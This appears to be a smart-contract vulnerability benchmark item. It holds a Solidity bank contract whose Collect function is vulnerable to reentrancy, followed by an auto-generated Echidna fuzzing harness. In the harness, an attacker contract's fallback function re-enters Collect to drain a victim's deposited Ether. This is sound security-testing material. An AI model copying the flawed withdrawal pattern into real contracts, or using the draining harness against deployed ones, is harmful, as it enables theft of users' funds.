/*
 * @source: etherscan.io 
 * @author: -
 * @vulnerable_at_lines: 54
 */

pragma solidity ^0.4.19;

contract PRIVATE_ETH_CELL
{
    mapping (address=>uint256) public balances;   
   
    uint public MinSum;
    
    LogFile Log;
    
    bool intitalized;
    
    function SetMinSum(uint _val)
    public
    {
        require(!intitalized);
        MinSum = _val;
    }
    
    function SetLogFile(address _log)
    public
    {
        require(!intitalized);
        Log = LogFile(_log);
    }
    
    function Initialized()
    public
    {
        intitalized = true;
    }
    
    function Deposit()
    public
    payable
    {
        balances[msg.sender]+= msg.value;
        Log.AddMessage(msg.sender,msg.value,"Put");
    }
    
    function Collect(uint _am)
    public
    payable
    {
        if(balances[msg.sender]>=MinSum && balances[msg.sender]>=_am)
        {
            balances[msg.sender]-=_am;
            if(msg.sender.call.value(_am)())
            {
                Log.AddMessage(msg.sender,_am,"Collect");
            }
            else
            {
                revert();
            }
        }
    }
    
    function() 
    public 
    payable
    {
        Deposit();
    }
    
}



contract LogFile
{
    struct Message
    {
        address Sender;
        string  Data;
        uint Val;
        uint  Time;
    }
    
    Message[] public History;
    
    Message LastMsg;
    
    function AddMessage(address _adr,uint _val,string _data)
    public
    {
        LastMsg.Sender = _adr;
        LastMsg.Time = now;
        LastMsg.Val = _val;
        LastMsg.Data = _data;
        History.push(LastMsg);
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
contract Victim {
    PRIVATE_ETH_CELL public target;
    constructor(PRIVATE_ETH_CELL _t) public payable {
        target = _t;
        target.Deposit.value(msg.value)();
    }
    function () public payable {}
}

contract EchidnaHarness {
    PRIVATE_ETH_CELL public target;
    LogFile public log;
    uint256 public deposited;
    uint256 public withdrawn;
    bool public inAttack;

    constructor() public payable {
        target = new PRIVATE_ETH_CELL();
        log = new LogFile();

        target.SetLogFile(address(log));
        target.SetMinSum(1 ether);
        target.Initialized();

        // victim deposits 4 ether of "other people's money"
        Victim v = (new Victim).value(4 ether)(target);

        // attacker deposits 1 ether of its own money
        target.Deposit.value(1 ether)();
        deposited = 1 ether;

        require(address(target).balance > deposited, "SETUP: no third-party funds");
        require(target.balances(address(this)) >= deposited, "SETUP: deposit not recorded");
    }

    function attack() public {
        inAttack = true;
        target.Collect(1 ether);
        inAttack = false;
        assert(withdrawn <= deposited);
    }

    function () public payable {
        if (inAttack) {
            withdrawn += msg.value;
            if (address(target).balance >= 1 ether) {
                target.Collect(1 ether);
            }
        }
    }
}
